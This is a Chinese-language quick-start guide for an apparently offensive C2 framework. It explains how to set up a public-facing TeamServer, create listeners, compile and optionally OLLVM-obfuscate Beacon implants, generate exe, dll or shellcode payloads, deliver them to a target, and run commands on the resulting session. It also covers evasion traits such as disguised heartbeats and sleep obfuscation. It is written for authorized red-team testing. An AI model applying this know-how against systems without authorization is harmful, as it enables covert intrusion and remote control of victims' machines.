# 快速开始

这篇带你从零编译三个组件，15 分钟内拿到第一个 Beacon 回连。前提是有一套授权测试环境：攻击机加 Windows 目标虚拟机。

## 0. 环境要求

| 组件 | 依赖 |
|---|---|
| TeamServer | Windows，随发布包提供（源码未公开） |
| Beacon | VS2022（或 Build Tools）+ "使用 C++ 的桌面开发"工作负载 + Win10/11 SDK；PatchBeacon 需 Go 1.21+（有预编译可免）；OLLVM 可选，默认安装路径以 Beacon 仓库构建脚本内的定义为准，可用 `OLLVM_DIR` 环境变量覆盖 |
| Client | Go 1.25、Node ≥22、`wails3` CLI（v3.0.0-beta.15）；Windows 10 1803+ 自带 WebView2 |

## 1. 启动 TeamServer

拿到 TeamServer 发布包（含 `TeamServer.exe` 和 `static/` 模板目录），解压到工作目录。

从 `config.example.yaml` 复制一份 `config.yaml`，至少改这两行：

```yaml
TeamServer:
  password: "一个足够强的统一密码"   # 操作员登录密码（必填）
  jwt_secret:   "≥32 字节的随机串"   # 过短将拒绝启动
```

然后启动：

```bash
TeamServer.exe
```

API 监听 `https://0.0.0.0:8080`（`TeamServer.host/port`），强制 HTTPS，需要证书 `static/server.crt|key`。数据落在 `teamserver.db`（SQLite WAL），日志在 `logs/zap.log`。日常运维数据不用敲命令：装好客户端后，『运维』页直接看服务端健康（版本、运行时长、DB 状态、在线 Beacon/监听器数）和操作审计流水。6060 的 expvar 是给脚本和深度排查用的：把 `observability.metrics_enabled` 设为 true，访问 `http://127.0.0.1:6060/debug/vars`（expvar JSON）；根路径没有内容，直接访问 6060 返回 404 是正常的，指标只在 `/debug/vars`。

> **部署提示**：TeamServer 通常就部署在公网 VPS 上，API 端口和 Listener 端口都会暴露在公网，这是预期形态。API 有三层防护：统一密码验证、登录限速（5 次失败锁 5 分钟/IP）、JWT 鉴权；未匹配任何路由的探测请求（admin.php、wp-login.php 这类）返回伪装 404 页，已匹配路由的业务 404 正常返回 JSON。配置时把 `password` 设成足够强的随机密码（它是公网侧的主要门槛），`jwt_secret` 换成 32 字节以上的随机串。有条件的话可以用防火墙把 API 端口限制到操作员出口 IP，属于可选加固；Listener 端口必须对目标网络开放，不要限。

## 2. 编译并启动客户端

```bash
cd <Client 仓库>
wails3 task build          # 产出 bin/client.exe（Windows NSIS 包: wails3 task package）
```

启动 `client.exe`，停在登录页，下一步登录。

## 3. 登录

登录页填三项：

- **服务器地址**：`https://<TeamServer 地址>:8080`（会自动补全协议）
- **用户名**：自定义的操作员别名，1 到 32 字节。它只是个会话别名，全局唯一，被占用的名字再登会返回 409
- **密码**：第 1 步 `config.yaml` 里设的统一密码

![登录界面](images/02-01-login.png)

点登录，客户端会连上 WebSocket 进入会话列表（Agent 没上线前是空状态）。

凭据默认只放在进程内存里（断线时用于静默重登），勾选"记住密码"才落盘。JWT 默认 12 小时有效；断线后有 60 秒宽限期，期内重连不丢会话。

不想开 GUI 也可以直接 API 登录拿 token，后面几步的 curl 都用它：

```bash
curl -k -X POST https://127.0.0.1:8080/api/v1/login \
  -d '{"username":"operator1","password":"..."}'
# → {"token":"<JWT>"}
```

## 4. 创建第一个监听器

方式 A：**客户端 GUI**（推荐）。生成监听器页还没建过监听器时是张空态卡片，点右上角"新建监听器"：

![监听器页空状态](images/02-02-listener-empty.png)

在部署弹窗里填名称、传输协议、监听器类型和 C2 Profile，Bind/Callback 端点与通信加密密钥（AES Key，点"重新生成"随机出）：

![部署新监听器](images/02-03-listener-create.png)

类型选 external、协议 https，Callback Host 填攻击机可达 IP（不能用 0.0.0.0），profile 用 `http-default`。URL、User-Agent、sleep/jitter 这些由 c2profile YAML 管理，不用在弹窗里填。

方式 B：直接调 API（用第 3 步拿到的 token）：

```bash
curl -k -X POST https://127.0.0.1:8080/api/v1/listener/create \
  -H "Authorization: Bearer <JWT>" \
  -d '{
    "name": "demo-http",
    "protocol": "https",
    "listener_type": "external",
    "bind_addr": "0.0.0.0",
    "bind_port": 443,
    "callback_host": "<攻击机可达IP>",
    "config": { "profile": "http-default" }
  }'
```

内置 profile 有四个：`http-default`（sleep 3s/jitter 20，Cookie 伪装心跳，sleep obfuscation 默认开）、`http-interactive`（sleep 100ms，交互操作用）、`http-stager`（开启 stager 子服务）、`tcp-default`（external TCP）。详见[[监听器与 C2 Profile]]。

创建完回 Listener 页确认状态是 started。

![监听器部署完成，状态「已启动」](images/02-04-listener-created.png)

## 5. 编译 Beacon 模板并同步到 TeamServer

开发者一次性操作，如果 TeamServer 的 `static/beacon_templates/` 已经有模板，直接跳到第 6 步：

```bat
cd <Beacon 仓库>
build_all.bat                 :: 16 个产物（4 传输 × 2 架构 × exe/dll）
sync_teamserver_templates.bat :: PatchBeacon 补反射引导 stub + 复制到 TeamServer
```

`build_all.bat` 会顺序构建 `beacon_http_external / beacon_tcp_external / beacon_tcp_internal / beacon_smb_internal` 四种传输，乘上 `{amd64,x86}` 和 `{dll,exe}`，一共 16 个产物。`sync_teamserver_templates.bat` 把产物补丁后复制到 TeamServer 的 `static\beacon_templates\C-Beacon\`；OLLVM 混淆版进 `C-Beacon-Obf\`（要跑 `build_obf_templates_x64.bat`）。

## 6. 生成 payload 并投递

在生成监听器页，点监听器操作列的**生成**（截图里箭头指的那个）：

![操作列的「生成」入口](images/02-05-generate-entry.png)

弹出"生成 Beacon 客户端"：

![生成 Beacon 客户端弹窗](images/02-06-generate-beacon.png)

- 目标操作系统：Windows（也有 Linux 选项，走 Go beacon）；Arch 用 amd64
- 输出格式（Format）：`exe`（首次测试，返回 PE）、`dll`（反射加载）、`bin`（返回 shellcode）
- Beacon 类型：C-Beacon（C 实现，仅支持 Windows）或 Go-Beacon（Go 实现，Windows / Linux / macOS 都行）——截图选的是 Go-Beacon
- Stage 模式：Stagerless（完整 Payload）
- OLLVM 开关：仅 Windows x64 C-Beacon 的 stagerless 载荷可用，所以截图里它是灰的；打开后改用混淆模板生成

点**编译并保存**拿到 payload 文件，投递到目标机执行。生成过程会根据监听模式自动注入加密密钥与传输协议特征，不用手动配置。

## 7. 看到第一个上线

会话列表上会出现新条目，统计跳成 1 全部 / 1 在线。表格列有：ID、主机名、备注、用户、系统/架构、C2 协议、内网/外网 IP、进程 (PID)、策略 (S/J，即 sleep/jitter)、拓扑、最后心跳、状态。

![第一个 Agent 上线](images/02-08-first-agent.png)

右键打开控制台，BottomDock 会展开 ConsolePanel。控制台里跑两条命令确认：每行都带时间戳，`>` 是输入回显，`[*]` 开头的是结果：

```text
13:25:41 > whoami
13:25:41 [*] Administrator (User)
13:26:12 > sleep 5000 20
13:26:14 [*] Sleep policy updated: Interval=5000ms, Jitter=20%, hInstance=00007FF73EE80000
```

![控制台执行 whoami 与 sleep](images/02-09-console-commands.png)

sleep 生效后，会话表格的策略列会跟着变成 5s / 20%。上线之后建议先做三件事。

把心跳调"低而慢"：`sleep 300000 30`，需要交互时再切回小 sleep 或 `http-interactive` 风格。给会话写备注（右键 → 备注）和分组，主机多了不乱。最后去拓扑图看一眼单节点拓扑，之后可以试 `connect` / `link` 做 P2P 级联（见[[P2P 级联（Cascade）|P2P 级联]]）。

## 8. 下一步

- 命令全景 → [[命令参考]]
- OPSEC 能力与注意事项 → [[Beacon 概述]]
- 隧道代理 → [[隧道与代理]]
- 自动化（MCP） → [[BOF 与插件系统]]
